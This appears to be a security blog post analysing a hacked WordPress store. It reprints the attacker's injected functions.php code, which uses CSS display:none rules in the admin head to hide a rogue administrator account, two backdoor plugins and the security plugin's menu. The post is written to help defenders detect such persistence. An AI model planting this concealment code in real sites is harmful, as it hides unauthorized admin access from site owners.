---
title: 'Finding a WordPress admin account hidden with CSS'
description: 'We debugged a WordPress slot spam infection and found an attacker hiding a rogue admin account and backdoor plugins with a CSS override in functions.php.'
publishDate: '2 April 2026'
coverImage:
  src: './cover.webp'
  alt: 'The WordPress users screen counts Administrator (3) but shows two rows, the third, user-1087, hidden; beside it the code from functions.php: add_action(''admin_head'', ''my_custom_css_do'') and the rule .users-php .users tr[id="user-1087"] { display:none; }'
tags: ['wordpress', 'security', 'php', 'incident-response']
---

_The client isn't named, and what could identify them is covered in the screenshots._

We spent three hours pulling apart a compromised e-commerce site. The symptom was glaring. The frontend of the store was plastered with Indonesian gambling posts pushing "Demo Slot Tema Asia" and "Slot Deposit 5000".

![The storefront overrun with slot spam posts injected by the attacker](./spam-frontend.jpg)

We assumed the usual entry point: a vulnerable plugin allowing unauthenticated post creation. We purged the database of the SEO spam easily enough. The real problem was finding out how the attacker was maintaining access.

> **Key Takeaways**
>
> - During incident response, don't trust the dashboard. Check users and roles in `wp_users` and `wp_usermeta` directly.
> - Seven CSS rules in the theme's `functions.php` hid an admin account, two backdoor plugins and the iThemes Security menu.
> - A security plugin can't warn you once the attacker hides its dashboard with `display: none`.

## The discrepancy: a ghost admin in the UI

We checked the WordPress users list to audit administrator accounts. The UI showed an immediate discrepancy. The aggregate count at the top of the table clearly registers "Administrator (3)", but the data table only renders two rows.

![WordPress admin users list showing Administrator count of 3 but only two visible rows](./ghost-admin-count.jpg)

A quick glance at the list misses this. One administrator account was invisible to the site owner.

### Bypassing visual audits

Attackers usually build persistence by dropping obfuscated PHP shells in the `uploads` directory or burying base64-encoded strings deep in database transients. This attacker took a simpler, lazier route. They altered the presentation layer to blind the site admins.

## The persistence layer: a CSS injection in functions.php

By checking the active theme files, we found a crude injection appended to the end of `wp-content/themes/botiga/functions.php`.

![Diff view of the Botiga theme's functions.php showing the injected CSS payload appended after the original closing brace](./functions-php-diff.jpg)

The attacker hooked into `admin_head` to echo a raw `<style>` block directly into the WordPress admin dashboard.

### Analysing the attack code

Here is the payload we extracted:

```php
add_action('admin_head', 'my_custom_css_do');
function my_custom_css_do() {
echo '<style>
#wpadminbar #wp-admin-bar-hide-notifications {display:none;}
#adminmenu li#menu-users li:nth-of-type(5) {display:none;}
#adminmenu li#toplevel_page_itsec-dashboard {display:none;}
.plugins-php .plugins tr[data-slug="temporary-login-without-password"]{ display:none; }
.users-php .users tr[id="user-1087"]{ display:none; }
#adminmenu li#toplevel_page_manage_notices_settings {display:none;}
.plugins-php .plugins tr[data-slug="wp-hide-backed-notices"]{ display:none; }
</style>';
}
```

The mechanism relies entirely on CSS `display: none` to hide UI elements. Line by line:

| Rule in the payload                                                      | What it hides                                           |
| ------------------------------------------------------------------------ | ------------------------------------------------------- |
| `#wpadminbar #wp-admin-bar-hide-notifications`                           | An admin-bar item named "hide notifications"            |
| `#adminmenu li#menu-users li:nth-of-type(5)`                             | The fifth link in the Users menu                        |
| `#adminmenu li#toplevel_page_itsec-dashboard`                            | The iThemes Security menu                               |
| `.plugins-php .plugins tr[data-slug="temporary-login-without-password"]` | The Temporary Login Without Password plugin in the list |
| `.users-php .users tr[id="user-1087"]`                                   | One administrator's row in the users list               |
| `#adminmenu li#toplevel_page_manage_notices_settings`                    | A notices plugin's settings menu                        |
| `.plugins-php .plugins tr[data-slug="wp-hide-backed-notices"]`           | The WP Hide Backend Notices plugin in the list          |

It targets specific DOM nodes to suppress warning notifications, hide the iThemes Security dashboard menu item, and cloak two specific backdoor plugins: "Temporary Login Without Password" and "WP Hide Backend Notices".

The fifth rule mattered most. `.users-php .users tr[id="user-1087"]` removes a specific user row from the admin panel view. Once we bypassed the UI and queried the database directly for ID 1087, we found our ghost administrator: an account named "AmranVai".

![The hidden AmranVai administrator account revealed after bypassing the CSS-hidden UI](./amranvai-revealed.jpg)

## Trade-offs of the DOM-level rootkit

Every technical choice has trade-offs, even for attackers. This method is cheap to implement. It requires no complex PHP logic and quietly bypasses basic security audits performed by non-technical store owners who only look at dashboards. But it breaks easily. Because the payload lives strictly in the active theme's `functions.php` file, a simple theme update or a switch to a default theme instantly strips the persistence mechanism and exposes the rogue user. It also shows up in any diff against the official theme.

You cannot trust the application UI when auditing a compromised system. If the environment is breached, the DOM is just another vector for obfuscation. Audit the raw database tables.
